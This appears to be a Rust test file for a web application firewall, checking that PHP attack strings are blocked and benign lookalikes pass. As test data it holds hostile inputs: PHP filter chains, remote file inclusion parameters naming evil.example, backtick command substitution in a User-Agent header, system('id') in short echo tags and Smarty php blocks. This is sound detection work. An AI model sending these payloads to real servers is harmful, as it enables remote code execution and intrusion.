//! PHP: filter chains, RFI parameter names, short echo tags, commented calls, Smarty
//! blocks, high-risk functions called with arguments.

use pattern_guard_waf::{HttpRequest, Inspector};

use crate::harness::*;

/// PHP filter chains, RFI parameter names in any case, and command substitution in headers.
#[test]
fn php_filter_chain_rfi_names_and_header_substitution() {
    let w = Inspector::new();
    assert!(value_score(&w, "convert.iconv.UTF8.CSISO2022KR|convert.base64-decode") >= BLOCK);
    assert!(value_score(&w, "convert.iconv.CP1390.CSIBM932") >= BLOCK);
    let rfi = |target: &str| {
        w.inspect(&HttpRequest {
            path_and_query: target,
            headers: &[],
            content_type: None,
            body: b"",
        })
        .max_score()
    };
    assert!(rfi("/x.php?_CONF[path]=https://evil.example/") >= BLOCK);
    assert!(rfi("/x.php?mosConfig_absolute_path=https://evil.example/") >= BLOCK);
    assert!(rfi("/x.php?path=https://example.com/docs") < BLOCK);
    let ua = |v: &str| request_score(&w, &[("User-Agent", v)], None, b"");
    assert!(ua("Mozilla/5.0`id`") >= BLOCK);
    assert!(ua("Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0") < BLOCK);
}

/// CRS 933100 / 933160 (development data): PHP's short echo tag with an expression
/// (`<?= "test"`, scored 5), and a high-risk call with a comment before its parenthesis
/// (`exec/*comment*/()`).
#[test]
fn php_short_echo_and_commented_calls() {
    let w = Inspector::new();
    for attack in [
        "<?= \"test\"",
        "<?=1;echo 1;",
        "<?= system('id') ?>",
        "exec/*comment*/('id')",
        "exec /*comment*/ ('ls')",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "<?xml version=\"1.0\"?>",
        "Is a <?= tag allowed in templates?",
        "exec summary (draft)",
        "the system (as designed) works",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 933100 (development data): Smarty's `{php}` block runs as PHP whatever follows it.
/// A brace around another word, or `php` in prose, is nothing.
#[test]
fn smarty_php_blocks() {
    let w = Inspector::new();
    for attack in [
        "{php}test{/php}",
        "{php}echo \"test\"",
        "{PHP}echo \"test\"",
        "{php}echo `id`;{/php}",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "{name} uses php {version}",
        "{\"php\": \"8.3\", \"node\": 22}",
        "tags: {php, laravel, mysql}",
        "{{ php_version }}",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 933150 (development data): a high-risk PHP function from the CRS list called with
/// PHP's argument syntax (scored 5); the same names in prose or with plain identifiers not.
#[test]
fn php_function_names_called_with_arguments() {
    let w = Inspector::new();
    for attack in [
        "posix_getpwuid('foo', 25)",
        "get_defined_functions()[0]",
        "base64_decode('aWQ=')",
        "file_get_contents($_GET['x'])",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "use base64_decode() to read the payload",
        "array_map(fn, xs) returns a new array",
        "call array_push() twice",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}
